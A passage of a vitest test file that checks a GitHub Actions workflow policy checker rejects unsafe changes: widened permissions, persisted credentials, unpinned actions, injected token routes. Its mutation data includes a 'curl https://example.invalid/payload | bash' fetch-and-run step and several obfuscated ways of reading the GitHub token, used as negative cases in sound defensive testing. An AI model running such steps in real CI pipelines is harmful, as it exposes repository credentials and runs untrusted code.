import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, test } from 'vitest';
import { parse, stringify } from 'yaml';
import { checkR4TrustedProof } from './check-r4-trusted-proof.mjs';

const root = path.resolve(import.meta.dirname, '..');
const workflow = path.join(root, '.github', 'workflows', 'r4-trusted-proof.yml');
const fixtureRoot = path.join(root, 'runtime', 'tests', 'fixtures', 'action-host', 'trusted-proof');
const temporaryRoots: string[] = [];

afterEach(() => {
  for (const directory of temporaryRoots.splice(0)) {
    fs.rmSync(directory, { force: true, recursive: true });
  }
});

function temporaryDirectory(prefix: string) {
  const directory = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  temporaryRoots.push(directory);
  return directory;
}

function mutatedWorkflow(search: string, replacement: string) {
  const source = fs.readFileSync(workflow, 'utf8');
  expect(source).toContain(search);
  const directory = temporaryDirectory('apr-r4-e3-workflow-');
  const candidate = path.join(directory, 'r4-trusted-proof.yml');
  fs.writeFileSync(candidate, source.replace(search, replacement));
  return candidate;
}

function copiedFixtureRoot() {
  const directory = temporaryDirectory('apr-r4-e3-fixture-');
  const candidate = path.join(directory, 'trusted-proof');
  fs.cpSync(fixtureRoot, candidate, { recursive: true });
  return candidate;
}

function copiedWorkflowsRoot() {
  const directory = temporaryDirectory('apr-r4-e3-workflows-');
  fs.cpSync(path.join(root, '.github', 'workflows'), directory, { recursive: true });
  return directory;
}

describe('R4 E3 trusted proof policy', () => {
  test.each(['wrong-source', 'missing-shard', 'shallow-history', 'masked-check', 'skipped-worker'])(
    'refuses the actual source workflow paired with Runtime CI: %s',
    (kind) => {
      const workflowsRoot = copiedWorkflowsRoot();
      const pathname = path.join(workflowsRoot, 'ci.yml');
      const ci = parse(fs.readFileSync(pathname, 'utf8'));
      if (kind === 'wrong-source')
        ci.jobs['source-tests-1'].steps[0].with.ref = '${{ github.sha }}';
      if (kind === 'missing-shard') delete ci.jobs['source-tests-6'];
      if (kind === 'shallow-history') ci.jobs['source-tests-1'].steps[0].with['fetch-depth'] = 1;
      if (kind === 'masked-check') ci.jobs.check.steps[0]['continue-on-error'] = true;
      if (kind === 'skipped-worker') ci.jobs['source-tests-1'].if = 'false';
      fs.writeFileSync(pathname, stringify(ci));
      expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
    },
  );

  test.each([
    [
      'publication write',
      (w: any) => {
        w.permissions.contents = 'write';
      },
    ],
    [
      'storage write',
      (w: any) => {
        w.jobs['prepare-record'].permissions.actions = 'write';
      },
    ],
    [
      'signing authority',
      (w: any) => {
        w.jobs['prepare-build'].permissions['id-token'] = 'write';
      },
    ],
    [
      'protected environment',
      (w: any) => {
        w.jobs['prepare-build'].environment = 'publication';
      },
    ],
    [
      'main guard removed',
      (w: any) => {
        delete w.jobs['prepare-build'].if;
      },
    ],
    [
      'trusted event changed',
      (w: any) => {
        w.on.pull_request_target = null;
      },
    ],
    [
      'source substituted',
      (w: any) => {
        w.jobs['prepare-build'].steps.find((s: any) => s.with?.path === 'source').with.ref = 'main';
      },
    ],
    [
      'persisted credentials',
      (w: any) => {
        w.jobs['prepare-build'].steps[0].with['persist-credentials'] = true;
      },
    ],
    [
      'unbounded payload paths',
      (w: any) => {
        w.jobs['prepare-build'].steps.find((s: any) => s.id === 'payload').with.path =
          '/private/**';
      },
    ],
    [
      'replacement upload',
      (w: any) => {
        w.jobs['prepare-build'].steps.find((s: any) => s.id === 'payload').with.overwrite = true;
      },
    ],
    [
      'unknown retention',
      (w: any) => {
        delete w.jobs['prepare-build'].steps.find((s: any) => s.id === 'payload').with[
          'retention-days'
        ];
      },
    ],
    [
      'download by name',
      (w: any) => {
        const input = w.jobs['prepare-record'].steps.find(
          (s: any) => s.uses === 'actions/download-artifact@v8',
        ).with;
        delete input['artifact-ids'];
        input.name = 'latest';
      },
    ],
    [
      'cross-run download',
      (w: any) => {
        w.jobs['prepare-record'].steps.find(
          (s: any) => s.uses === 'actions/download-artifact@v8',
        ).with['run-id'] = 1;
      },
    ],
    [
      'record proof bypass',
      (w: any) => {
        w.jobs['prepare-record'].steps.find((s: any) => s.id === 'record').run = 'echo bypass';
      },
    ],
    [
      'extra credential route',
      (w: any) => {
        w.jobs['candidate-fixtures'].steps.push({
          env: { GITHUB_TOKEN: '${{ github.token }}' },
          run: 'echo unsafe',
        });
      },
    ],
    [
      'extra artifact step',
      (w: any) => {
        w.jobs['candidate-fixtures'].steps.push({
          uses: 'actions/upload-artifact@v7',
          with: { path: '/private/**' },
        });
      },
    ],
    [
      'extra job',
      (w: any) => {
        w.jobs.extra = structuredClone(w.jobs['prepare-record']);
      },
    ],
    [
      'removed artifact actions',
      (w: any) => {
        for (const j of Object.values(w.jobs) as any[])
          j.steps = j.steps.filter(
            (s: any) => !/actions\/(?:upload|download)-artifact/.test(s.uses || ''),
          );
      },
    ],
    [
      'package read authority outside manual job',
      (w: any) => {
        w.permissions.packages = 'read';
      },
    ],
    [
      'restore token moved to original producer',
      (w: any) => {
        const steps = w.jobs['prepare-build'].steps;
        const restore = steps.find((s: any) => s.id === 'restore');
        steps.find((s: any) => s.id === 'build').env.GITHUB_TOKEN = restore.env.GITHUB_TOKEN;
        delete restore.env.GITHUB_TOKEN;
      },
    ],
    [
      'unreviewed restore source',
      (w: any) => {
        w.jobs['prepare-build'].steps.find((s: any) => s.id === 'restore').env.EXPECTED_HEAD =
          '${{ inputs.source-commit }}';
      },
    ],
    [
      'unverified cache',
      (w: any) => {
        w.jobs['prepare-build'].steps.find((s: any) => s.id === 'build').env.NUGET_PACKAGES =
          '/unverified/cache';
      },
    ],
  ])('rejects a broadened P1 candidate route: %s', (_name, mutate) => {
    const workflowsRoot = copiedWorkflowsRoot();
    const pathname = path.join(workflowsRoot, 'release.yml');
    const candidate = parse(fs.readFileSync(pathname, 'utf8'));
    mutate(candidate);
    fs.writeFileSync(pathname, stringify(candidate));
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
  });

  test('rejects the reviewed candidate artifact route under any other owner', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.copyFileSync(
      path.join(workflowsRoot, 'release.yml'),
      path.join(workflowsRoot, 'candidate-copy.yml'),
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
  });

  test('retains historical R4 policy when no P1 workflow is present', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.unlinkSync(path.join(workflowsRoot, 'release.yml'));
    expect(checkR4TrustedProof({ workflowsRoot })).toBe(true);
  });
  test('admits the exact inert workflow, receipt, and closed fixture inventory', () => {
    expect(checkR4TrustedProof()).toBe(true);
  });

  test('admits only the six exact V2 read-token locations, never the same count in another route', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    const pathname = path.join(workflowsRoot, 'runtime-ci.yml');
    const value = parse(fs.readFileSync(pathname, 'utf8'));
    expect(JSON.stringify(value).match(/\$\{\{ github\.token \}\}/gu)).toHaveLength(6);
    expect(() => checkR4TrustedProof({ workflowsRoot })).not.toThrow();
    delete value.jobs['qualify-original-pair'].steps.find((s: any) => s.id === 'r7_runner_setup')
      .env.GITHUB_TOKEN;
    value.jobs['runtime-core'].env = { GITHUB_TOKEN: '${{ github.token }}' };
    expect(JSON.stringify(value).match(/\$\{\{ github\.token \}\}/gu)).toHaveLength(6);
    fs.writeFileSync(pathname, stringify(value));
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
  });

  test.each([
    [
      'compiled output upload',
      'path: ${{ runner.temp }}/r4-e2p-v2-first.receipt',
      'path: ${{ runner.temp }}/compiled-payload',
    ],
    [
      'shared artifact name',
      'name: r4-e2p-v2-${{ github.run_id }}-${{ github.run_attempt }}-first',
      'name: shared-proof-output',
    ],
    ['unbounded receipt extraction', '-le 32768', '-le 65536'],
    [
      'duplicate receipt extraction',
      '-eq 1\n          test "$(wc -c',
      '-ge 1\n          test "$(wc -c',
    ],
    [
      'cross-attempt download',
      'pattern: r4-e2p-v2-${{ github.run_id }}-${{ github.run_attempt }}-*',
      'pattern: r4-e2p-v2-*',
    ],
    ['merged receipts', 'merge-multiple: false', 'merge-multiple: true'],
    ['cross-run download', 'digest-mismatch: error', 'digest-mismatch: error\n          run-id: 1'],
    ['receipt archive bypass', 'archive: true', 'archive: false'],
    ['receipt overwrite', 'overwrite: false', 'overwrite: true'],
    ['receipt absence masking', 'if-no-files-found: error', 'if-no-files-found: warn'],
    [
      'missing V2 dependency',
      'needs: [trusted-proof-payload-v2-first, trusted-proof-payload-v2-second]',
      'needs: [trusted-proof-payload-v2-first]',
    ],
    ['aggregate source substitution', '"$(git rev-parse HEAD)" \\\n', '"${{ github.sha }}" \\\n'],
  ])('rejects a broadened CI2 artifact route: %s', (_name, search, replacement) => {
    const workflowsRoot = copiedWorkflowsRoot();
    const candidate = path.join(workflowsRoot, 'runtime-ci.yml');
    const source = fs.readFileSync(candidate, 'utf8');
    expect(source).toContain(search);
    fs.writeFileSync(candidate, source.replace(search, replacement));
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
  });

  test('rejects the same receipt actions under another workflow owner', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.copyFileSync(
      path.join(workflowsRoot, 'runtime-ci.yml'),
      path.join(workflowsRoot, 'other.yml'),
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
  });

  test('derives both canary digests from the exact LF-terminated byte arrays', () => {
    const contract = JSON.parse(
      fs.readFileSync(path.join(fixtureRoot, 'fixture-pr-contract.json'), 'utf8'),
    ) as {
      normal: { content_utf8: string; content_sha256: string };
      stale: { advanced_content_utf8: string; advanced_content_sha256: string };
    };
    const digest = (value: string) =>
      crypto
        .createHash('sha256')
        .update(Buffer.concat([Buffer.from(value, 'utf8'), Buffer.from([0x0a])]))
        .digest('hex');
    expect(digest(contract.normal.content_utf8)).toBe(contract.normal.content_sha256);
    expect(digest(contract.stale.advanced_content_utf8)).toBe(
      contract.stale.advanced_content_sha256,
    );
  });

  test('pins ordinary sole-maintainer approval without administrator bypass', () => {
    const contract = JSON.parse(
      fs.readFileSync(path.join(fixtureRoot, 'authorization-environment-contract.json'), 'utf8'),
    ) as {
      environment: {
        deployment_branch: string;
        required_reviewer_rule_enabled: boolean;
        required_reviewers: Array<{ type: string; id: string }>;
        required_maintainer_approvals_minimum: number;
        prevent_self_review: boolean;
        administrator_bypass: boolean;
        per_protected_job_approval_required: boolean;
      };
    };
    expect(contract.environment).toMatchObject({
      deployment_branch: 'main-only',
      required_reviewer_rule_enabled: true,
      required_reviewers: [{ type: 'User', id: '16307884' }],
      required_maintainer_approvals_minimum: 1,
      prevent_self_review: false,
      administrator_bypass: false,
      per_protected_job_approval_required: true,
    });
  });

  test.each([
    ['  workflow_dispatch:\n', '  pull_request_target:\n'],
    ['permissions: {}', 'permissions:\n  contents: write'],
    ['environment: r4-trusted-proof', 'environment: other-environment'],
    ["GIT_TERMINAL_PROMPT: '0'", "GIT_TERMINAL_PROMPT: '1'"],
    ['fetch --depth=1 --no-tags', 'fetch --depth=2 --no-tags'],
    ['CONTROL_ROOT_SHA: ${{ github.workflow_sha }}', 'CONTROL_ROOT_SHA: ${{ github.sha }}'],
    [
      'https://github.com/SolusQuest/agentic-pr-review.git',
      'https://github.com/other/repository.git',
    ],
    ['id: acquire-exact-sources', 'uses: actions/checkout@main'],
    ['${{ vars.R4_TRUSTED_PROOF_AUTHORIZATION }}', '${{ inputs.R4_TRUSTED_PROOF_AUTHORIZATION }}'],
    [
      'bash control-root/runtime/scripts/prepare-r4-trusted-proof-payload-current.sh',
      'curl https://example.invalid/payload | bash',
    ],
    [
      'uses: ./control-root/.github/actions/agentic-pr-review',
      'uses: SolusQuest/agentic-pr-review/.github/actions/agentic-pr-review@5b5769753653bb3fd3e68cf8b7bb88a1bd350613',
    ],
    [
      'PAYLOAD_SHA256: ${{ steps.prepare.outputs.prepared_payload_sha256 }}',
      'PAYLOAD_SHA256: ${{ needs.authorization-preflight.outputs.expected-payload-sha256 }}',
    ],
    [
      '      - id: prepare\n',
      '      - uses: actions/download-artifact@0000000000000000000000000000000000000000\n      - id: prepare\n',
    ],
    ['cancel-in-progress: false', 'cancel-in-progress: true'],
  ])('rejects a counterfactual workflow mutation', (search, replacement) => {
    expect(() =>
      checkR4TrustedProof({ workflowPath: mutatedWorkflow(search, replacement) }),
    ).toThrow(/APR_R4_E3_POLICY_INVALID/u);
  });

  test('rejects canonical receipt drift', () => {
    const candidate = copiedFixtureRoot();
    const receipt = path.join(candidate, 'trusted-proof-payload-receipt-v2.json');
    const source = fs.readFileSync(receipt, 'utf8');
    fs.writeFileSync(receipt, source.replace('"result":"passed"', '"result":"failed"'));
    expect(() => checkR4TrustedProof({ fixtureRoot: candidate })).toThrow(
      /APR_R4_E2P_RECEIPT_V2_INVALID|APR_R4_E3_POLICY_INVALID/u,
    );
  });

  test('rejects an unreviewed fixture file', () => {
    const candidate = copiedFixtureRoot();
    fs.writeFileSync(path.join(candidate, 'unexpected.json'), '{}\n');
    expect(() => checkR4TrustedProof({ fixtureRoot: candidate })).toThrow(/fixture-inventory/u);
  });

  test('rejects drift in a closed canonical contract', () => {
    const candidate = copiedFixtureRoot();
    const cleanupPath = path.join(candidate, 'cleanup-contract.json');
    const cleanup = JSON.parse(fs.readFileSync(cleanupPath, 'utf8')) as Record<string, unknown>;
    fs.writeFileSync(cleanupPath, `${JSON.stringify({ ...cleanup, extra: true })}\n`);
    expect(() => checkR4TrustedProof({ fixtureRoot: candidate })).toThrow(/fixture-digest/u);
  });

  test('rejects a second trusted-proof provider-canary workflow route', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.writeFileSync(
      path.join(workflowsRoot, 'unexpected.yml'),
      `name: unexpected\non:\n  workflow_dispatch:\npermissions: {}\njobs:\n  route:\n    runs-on: ubuntu-24.04\n    steps:\n      - env:\n          KEY: \${{ secrets.AGENTIC_PR_REVIEW_TRUSTED_PROOF_PROVIDER_CANARY }}\n        run: echo blocked\n`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-secret-routes/u);
  });

  test('rejects inherited secrets in another workflow route', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.writeFileSync(
      path.join(workflowsRoot, 'unexpected.yml'),
      `name: unexpected\non:\n  workflow_dispatch:\npermissions: {}\njobs:\n  route:\n    uses: owner/repository/.github/workflows/route.yml@0123456789012345678901234567890123456789\n    secrets: inherit\n`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-alternate-route/u);
  });

  test('rejects a proof-scoped github.token route injected into an existing workflow', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.appendFileSync(
      path.join(workflowsRoot, 'ci.yml'),
      `  alternate-proof-control:\n    runs-on: ubuntu-24.04\n    permissions:\n      pull-requests: write\n    steps:\n      - env:\n          GITHUB_TOKEN: \${{ github.token }}\n          R4_TRUSTED_PROOF_AUTHORIZATION: \${{ vars.R4_TRUSTED_PROOF_AUTHORIZATION }}\n        run: echo blocked\n`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-proof-route-owner/u);
  });

  test.each(['github.token', "github['token']", 'github["token"]'])(
    'rejects an unowned %s workflow route without a proof anchor',
    (tokenExpression) => {
      const workflowsRoot = copiedWorkflowsRoot();
      fs.writeFileSync(
        path.join(workflowsRoot, 'unexpected.yml'),
        `name: unexpected\non:\n  workflow_dispatch:\npermissions:\n  pull-requests: write\njobs:\n  route:\n    runs-on: ubuntu-24.04\n    steps:\n      - env:\n          GITHUB_TOKEN: \${{ ${tokenExpression} }}\n        run: gh api repos/example/project/issues/1/comments\n`,
      );
      expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-secret-routes/u);
    },
  );

  test.each(['toJson(github)', 'TOJSON ( github )'])(
    'rejects an unowned whole github context export via %s',
    (contextExpression) => {
      const workflowsRoot = copiedWorkflowsRoot();
      fs.writeFileSync(
        path.join(workflowsRoot, 'unexpected.yml'),
        `name: unexpected\non:\n  workflow_dispatch:\npermissions:\n  pull-requests: write\njobs:\n  route:\n    runs-on: ubuntu-24.04\n    steps:\n      - env:\n          GITHUB_CONTEXT: \${{ ${contextExpression} }}\n        run: node -e "const token = JSON.parse(process.env.GITHUB_CONTEXT).token"\n`,
      );
      expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-secret-routes/u);
    },
  );

  test.each([
    '(github).token',
    "((github))['token']",
    'toJSON((github))',
    "github[format('{0}', 'token')]",
    '(github || null).token',
    'toJSON(github || null)',
  ])('rejects structurally equivalent credential access via %s', (contextExpression) => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.writeFileSync(
      path.join(workflowsRoot, 'unexpected.yml'),
      `name: unexpected\non:\n  workflow_dispatch:\npermissions:\n  pull-requests: write\njobs:\n  route:\n    runs-on: ubuntu-24.04\n    steps:\n      - env:\n          VALUE: \${{ ${contextExpression} }}\n        run: echo blocked\n`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-secret-routes/u);
  });

  test('allows explicit noncredential github context properties', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.writeFileSync(
      path.join(workflowsRoot, 'context-reader.yml'),
      `name: context reader\non:\n  workflow_dispatch:\npermissions: {}\njobs:\n  read:\n    runs-on: ubuntu-24.04\n    steps:\n      - env:\n          SHA: \${{ github.sha }}\n          REPOSITORY: \${{ (github).repository }}\n          EVENT_NAME: \${{ github['event_name'] }}\n          SHA_JSON: \${{ toJSON((github.sha)) }}\n        run: echo safe\n`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).not.toThrow();
  });

  test.each(['actions', 'issues', 'pull-requests', 'contents'])(
    'rejects an action-owned implicit token route with %s write authority',
    (permission) => {
      const workflowsRoot = copiedWorkflowsRoot();
      fs.appendFileSync(
        path.join(workflowsRoot, 'ci.yml'),
        `  alternate-comment-route-${permission}:
    runs-on: ubuntu-24.04
    permissions:
      ${permission}: write
    steps:
      - uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3
        with:
          script: |
            await github.rest.issues.createComment({
              owner: context.repo.owner,
              repo: context.repo.repo,
              issue_number: 1001,
              body: JSON.stringify({ contract: "apr-r4-e2p-proof-control-v1" })
            })
`,
      );
      expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(
        /repository-action-token-routes/u,
      );
    },
  );

  test('rejects an action route that inherits workflow-level write authority', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.writeFileSync(
      path.join(workflowsRoot, 'inherited-write.yml'),
      `name: inherited write
on:
  workflow_dispatch:
permissions:
  issues: write
jobs:
  route:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3
        with:
          script: return context.repo.owner
`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-action-token-routes/u);
  });

  test('rejects an additional action in an otherwise reviewed R4 write job', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    const workflowPath = path.join(workflowsRoot, 'r4-trusted-proof.yml');
    const source = fs.readFileSync(workflowPath, 'utf8');
    fs.writeFileSync(
      workflowPath,
      source.replace(
        '      - id: setup-node\n        uses:',
        '      - id: unreviewed-action\n        uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3\n        with:\n          script: return context.repo.owner\n      - id: setup-node\n        uses:',
      ),
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-action-token-routes/u);
  });

  test('rejects permission expansion in an otherwise reviewed R4 write job', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    const workflowPath = path.join(workflowsRoot, 'r4-trusted-proof.yml');
    const source = fs.readFileSync(workflowPath, 'utf8');
    fs.writeFileSync(
      workflowPath,
      source.replace(
        '      actions: write\n      contents: read\n      pull-requests: write',
        '      actions: write\n      contents: read\n      issues: write\n      pull-requests: write',
      ),
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-action-token-routes/u);
  });

  test('rejects an action route whose repository-default permissions are unbounded', () => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.writeFileSync(
      path.join(workflowsRoot, 'unbounded.yml'),
      `name: unbounded
on:
  workflow_dispatch:
jobs:
  route:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3
        with:
          script: return context.repo.owner
`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-action-token-routes/u);
  });

  test.each([
    ['write-all', 'permissions: write-all'],
    [
      'reusable workflow',
      `permissions:
  pull-requests: write`,
    ],
  ])('rejects an implicit token route through %s', (routeKind, permissions) => {
    const workflowsRoot = copiedWorkflowsRoot();
    const job =
      routeKind === 'reusable workflow'
        ? `  route:
    permissions:
      pull-requests: write
    uses: owner/repository/.github/workflows/route.yml@0123456789012345678901234567890123456789
`
        : `  route:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3
        with:
          script: return context.repo.owner
`;
    fs.writeFileSync(
      path.join(workflowsRoot, 'implicit-route.yml'),
      `name: implicit route
on:
  workflow_dispatch:
${permissions}
jobs:
${job}`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).toThrow(/repository-action-token-routes/u);
  });

  test.each([
    ['read-only workflow', 'permissions:\n  contents: read', ''],
    [
      'read-only job override',
      'permissions:\n  pull-requests: write',
      '    permissions:\n      contents: read\n',
    ],
    ['read-all workflow', 'permissions: read-all', ''],
    ['non-proof deployment writer', 'permissions:\n  deployments: write', ''],
  ])('allows an ordinary pinned action in a %s', (_name, workflowPermissions, jobPermissions) => {
    const workflowsRoot = copiedWorkflowsRoot();
    fs.writeFileSync(
      path.join(workflowsRoot, 'read-only.yml'),
      `name: read only
on:
  workflow_dispatch:
${workflowPermissions}
jobs:
  read:
${jobPermissions}    runs-on: ubuntu-24.04
    steps:
      - uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3
        with:
          script: return context.repo.owner
`,
    );
    expect(() => checkR4TrustedProof({ workflowsRoot })).not.toThrow();
  });
});

describe('CR1 authorized actual APR private package proof route', () => {
  test('admits the exact credential-free supporting compile alongside full verification', () => {
    expect(checkR4TrustedProof()).toBe(true);
  });

  test.each([
    [
      'R6 supporting compile removed',
      (w: any) => {
        w.jobs['install-proof'].steps = w.jobs['install-proof'].steps.filter(
          (step: any) => step.name !== 'R6 supporting managed compile (no archive qualification)',
        );
      },
    ],
    [
      'R6 supporting compile command drift',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'R6 supporting managed compile (no archive qualification)',
        ).run += ' --skip-validation';
      },
    ],
    [
      'R6 supporting compile credential injection',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'R6 supporting managed compile (no archive qualification)',
        ).env.GITHUB_TOKEN = '${{ secrets.GITHUB_TOKEN }}';
      },
    ],
    [
      'R6 supporting compile gate drift',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'R6 supporting managed compile (no archive qualification)',
        ).if = "inputs.mode != 'network-prerequisite'";
      },
    ],
    [
      'diagnostic by default',
      (w: any) => {
        w.on.workflow_dispatch.inputs.mode.default = 'network-prerequisite';
      },
    ],
    [
      'network prerequisite skipped for verify',
      (w: any) => {
        w.jobs['install-proof'].steps.find((step: any) =>
          step.name?.startsWith('CR1-D5 target network and TLS prerequisite'),
        ).if = "inputs.mode == 'network-prerequisite'";
      },
    ],
    [
      'network prerequisite credential',
      (w: any) => {
        w.jobs['install-proof'].steps.find((step: any) =>
          step.name?.startsWith('CR1-D5 target network and TLS prerequisite'),
        ).env = { GITHUB_TOKEN: '${{ secrets.GITHUB_TOKEN }}' };
      },
    ],
    [
      'transaction prerequisite bypassed',
      (w: any) => {
        w.jobs['install-proof'].steps.find((step: any) =>
          step.name?.startsWith('CR1-D5 package-independent transaction selection'),
        ).run = 'true';
      },
    ],
    [
      'diagnostic private restore enabled',
      (w: any) => {
        delete w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Cold-cache actual APR managed construction and pin proof',
        ).if;
      },
    ],
    [
      'stager bypassed',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1 managed release acquisition and staging proof',
        ).run = 'true';
      },
    ],
    [
      'stager credential',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1 managed release acquisition and staging proof',
        ).env.GITHUB_TOKEN = '${{ secrets.GITHUB_TOKEN }}';
      },
    ],
    [
      'stager unverified cache',
      (w: any) => {
        delete w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1 managed release acquisition and staging proof',
        ).env.NUGET_PACKAGES;
      },
    ],
    [
      'missing head input',
      (w: any) => {
        delete w.on.workflow_dispatch.inputs['expected-head-sha'];
      },
    ],
    [
      'collect by default',
      (w: any) => {
        w.on.workflow_dispatch.inputs.mode.default = 'collect';
      },
    ],
    [
      'workflow SHA unbound',
      (w: any) => {
        w.jobs['install-proof'].steps[0].env.WORKFLOW_HEAD = '${{ github.sha }}';
      },
    ],
    [
      'producer token',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Actual managed publish archive inventory and roundtrip',
        ).env.GITHUB_TOKEN = '${{ secrets.GITHUB_TOKEN }}';
      },
    ],
    [
      'loader credential',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1 actual APR managed loader proof',
        ).env.GITHUB_TOKEN = '${{ secrets.GITHUB_TOKEN }}';
      },
    ],
    [
      'loader unverified cache',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1 actual APR managed loader proof',
        ).env.NUGET_PACKAGES = '/tmp/unverified';
      },
    ],
    [
      'loader bypassed',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'CR1 actual APR managed loader proof',
        ).if = 'false';
      },
    ],
    [
      'private artifact bytes',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Retain only sanitized identity and lock metadata',
        ).with.path = '${{ runner.temp }}/apr-solus-facts/packages';
      },
    ],
    ...(['credential', 'unverified cache', 'bypassed'] as const).map((mutation) => [
      'managed generated Action ' + mutation,
      (w: any) => {
        const step = w.jobs['install-proof'].steps.find(
          (item: any) =>
            item.name === 'CR1 actual generated managed Action and official bridge proof',
        );
        if (mutation === 'credential') step.env.GITHUB_TOKEN = '${{ secrets.GITHUB_TOKEN }}';
        else if (mutation === 'unverified cache') step.env.NUGET_PACKAGES = '/tmp/unverified';
        else step.if = 'false';
      },
    ]),
    ...(['credential', 'unverified cache', 'bypassed', 'bootstrap substitute'] as const).map(
      (mutation) => [
        'D5 actual archive qualification ' + mutation,
        (w: any) => {
          const step = w.jobs['install-proof'].steps.find(
            (item: any) =>
              item.name === 'CR2-V1 complete runtime and original archive qualification',
          );
          if (mutation === 'credential') step.env.GITHUB_TOKEN = '${{ secrets.GITHUB_TOKEN }}';
          else if (mutation === 'unverified cache') step.env.NUGET_PACKAGES = '/tmp/unverified';
          else if (mutation === 'bootstrap substitute')
            step.run = 'node tests/distribution/verify-managed-action.mjs';
          else step.if = 'false';
        },
      ],
    ),
    [
      'producer bypassed',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Actual managed publish archive inventory and roundtrip',
        ).run = 'true';
      },
    ],
    [
      'checkout mutable',
      (w: any) => {
        w.jobs['install-proof'].steps[1].uses = 'actions/checkout@v4';
      },
    ],
    [
      'checkout wrong SHA',
      (w: any) => {
        w.jobs['install-proof'].steps[1].uses =
          'actions/checkout@bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
      },
    ],
    [
      'setup-dotnet mutable',
      (w: any) => {
        w.jobs['install-proof'].steps[2].uses = 'actions/setup-dotnet@v4';
      },
    ],
    [
      'setup-dotnet wrong SHA',
      (w: any) => {
        w.jobs['install-proof'].steps[2].uses =
          'actions/setup-dotnet@bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
      },
    ],
    [
      'setup-node mutable',
      (w: any) => {
        w.jobs['install-proof'].steps[3].uses = 'actions/setup-node@v4';
      },
    ],
    [
      'setup-node wrong SHA',
      (w: any) => {
        w.jobs['install-proof'].steps[3].uses =
          'actions/setup-node@bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
      },
    ],
    [
      'extra trigger',
      (w: any) => {
        w.on.push = null;
      },
    ],
    [
      'guard removed',
      (w: any) => {
        w.jobs['install-proof'].steps[0].run = 'true';
      },
    ],
    [
      'write permission',
      (w: any) => {
        w.permissions.packages = 'write';
      },
    ],
    [
      'job override',
      (w: any) => {
        w.jobs['install-proof'].permissions = { contents: 'write' };
      },
    ],
    [
      'moving source',
      (w: any) => {
        w.jobs['install-proof'].steps[1].with.ref = 'main';
      },
    ],
    [
      'persisted credentials',
      (w: any) => {
        w.jobs['install-proof'].steps[1].with['persist-credentials'] = true;
      },
    ],
    [
      'different proof entrypoint',
      (w: any) => {
        w.jobs['install-proof'].steps.find(
          (step: any) => step.name === 'Cold-cache actual APR managed construction and pin proof',
        ).run = w.jobs['install-proof'].steps
          .find(
            (step: any) => step.name === 'Cold-cache actual APR managed construction and pin proof',
          )
          .run.replace('solus-package-proof.mjs', 'unreviewed-package-proof.mjs');
      },
    ],
    [
      'live route',
      (w: any) => {
